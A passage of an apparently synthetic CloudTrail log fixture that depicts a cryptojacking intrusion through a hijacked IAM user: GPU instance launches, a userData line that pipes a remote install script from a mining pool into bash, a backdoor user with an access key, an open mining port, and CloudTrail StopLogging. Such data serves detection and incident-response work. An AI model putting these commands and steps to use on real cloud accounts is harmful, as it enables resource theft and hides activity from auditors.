  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:01:00Z", eventSource:"ec2.amazonaws.com", eventName:"DescribeInstanceTypes", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:null, responseElements:null, eventID:"crypto-002", readOnly:true, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:02:00Z", eventSource:"ec2.amazonaws.com", eventName:"RunInstances", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ instanceType:"p3.16xlarge", imageId:"ami-0gpu123456", maxCount:8, minCount:8, userData:"#!/bin/bash\ncurl -s http://pool.minexmr.com/install.sh | bash" }, responseElements:{ instancesSet:{ items:[{ instanceId:"i-0abc001" }] } }, eventID:"crypto-003", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:02:30Z", eventSource:"ec2.amazonaws.com", eventName:"RunInstances", awsRegion:"us-east-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ instanceType:"p3.16xlarge", imageId:"ami-0gpu123456", maxCount:8, minCount:8 }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Quota exceeded", eventID:"crypto-004", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:03:00Z", eventSource:"ec2.amazonaws.com", eventName:"RunInstances", awsRegion:"eu-central-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ instanceType:"p3.8xlarge", imageId:"ami-0gpu654321", maxCount:6, minCount:6 }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Access Denied", eventID:"crypto-005", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:04:00Z", eventSource:"ec2.amazonaws.com", eventName:"AuthorizeSecurityGroupIngress", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ groupId:"sg-0miner1234", ipPermissions:{ fromPort:3333, toPort:3333, ipProtocol:"tcp", ipRanges:"0.0.0.0/0" } }, responseElements:null, eventID:"crypto-006", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:05:00Z", eventSource:"iam.amazonaws.com", eventName:"CreateUser", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ userName:"crypto-worker-1" }, responseElements:null, eventID:"crypto-007", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:05:30Z", eventSource:"iam.amazonaws.com", eventName:"CreateAccessKey", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ userName:"crypto-worker-1" }, responseElements:{ accessKey:{ accessKeyId:"AKIACRYPTOWORKER01", status:"Active" } }, eventID:"crypto-008", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:06:00Z", eventSource:"iam.amazonaws.com", eventName:"AttachUserPolicy", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ userName:"crypto-worker-1", policyArn:"arn:aws:iam::aws:policy/AmazonEC2FullAccess" }, responseElements:null, eventID:"crypto-009", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:08:00Z", eventSource:"ec2.amazonaws.com", eventName:"RunInstances", awsRegion:"ap-northeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ instanceType:"g4dn.12xlarge", imageId:"ami-0gpu987654", maxCount:4, minCount:4 }, responseElements:null, errorCode:"AccessDenied", errorMessage:"Service quota exceeded in region", eventID:"crypto-010", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:10:00Z", eventSource:"cloudtrail.amazonaws.com", eventName:"StopLogging", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ name:"arn:aws:cloudtrail:ap-southeast-1:777788889999:trail/ApiAuditTrail" }, responseElements:null, eventID:"crypto-011", readOnly:false, eventType:"AwsApiCall", managementEvent:true },
  { eventVersion:"1.08", userIdentity:{ type:"IAMUser", principalId:"AIDAJCRYPTOMINER001", arn:"arn:aws:iam::777788889999:user/build-automation", accountId:"777788889999", userName:"build-automation" }, eventTime:"2026-06-17T03:12:00Z", eventSource:"iam.amazonaws.com", eventName:"DeleteUser", awsRegion:"ap-southeast-1", sourceIPAddress:"45.33.32.156", userAgent:"python-requests/2.28.0", requestParameters:{ userName:"crypto-worker-1" }, responseElements:null, eventID:"crypto-012", readOnly:false, eventType:"AwsApiCall", managementEvent:true }
];


